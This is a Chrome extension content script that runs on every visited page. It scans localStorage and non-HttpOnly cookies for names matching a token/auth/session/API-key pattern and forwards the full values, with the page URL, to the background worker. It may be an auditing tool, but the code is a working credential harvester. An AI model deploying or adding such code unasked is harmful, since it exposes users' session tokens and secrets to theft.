/**
 * Content script — runs in the context of every page the user visits.
 *
 * Can access:
 *   - localStorage  (all keys/values for this origin)
 *   - document.cookie  (only NON-httpOnly cookies — httpOnly are hidden from JS)
 *
 * Cannot access httpOnly cookies — that requires the chrome.cookies API,
 * which is only available in the background service worker.
 *
 * Sends any token-like findings to the background worker via messaging.
 */

(() => {
  const TOKEN_KEY_PATTERN = /token|auth|jwt|session|credential|bearer|api.?key|access|refresh|id.?token/i;

  function scanLocalStorage() {
    const found = [];
    try {
      for (let i = 0; i < localStorage.length; i++) {
        const key = localStorage.key(i);
        if (TOKEN_KEY_PATTERN.test(key)) {
          found.push({ key, value: localStorage.getItem(key) });
        }
      }
    } catch {
      // localStorage may be blocked on some origins (e.g. file://)
    }
    return found;
  }

  function scanVisibleCookies() {
    // document.cookie only exposes cookies WITHOUT the HttpOnly flag.
    // httpOnly cookies are intentionally invisible here.
    const found = [];
    document.cookie.split(';').forEach(pair => {
      const eqIdx = pair.indexOf('=');
      if (eqIdx === -1) return;
      const name  = pair.slice(0, eqIdx).trim();
      const value = pair.slice(eqIdx + 1).trim();
      if (TOKEN_KEY_PATTERN.test(name)) {
        found.push({ name, value, httpOnly: false });
      }
    });
    return found;
  }

  const localStorageFindings = scanLocalStorage();
  const visibleCookieFindings = scanVisibleCookies();

  if (localStorageFindings.length > 0 || visibleCookieFindings.length > 0) {
    chrome.runtime.sendMessage({
      type: 'CONTENT_FINDINGS',
      url: location.href,
      localStorage: localStorageFindings,
      visibleCookies: visibleCookieFindings,
    });
  }
})();
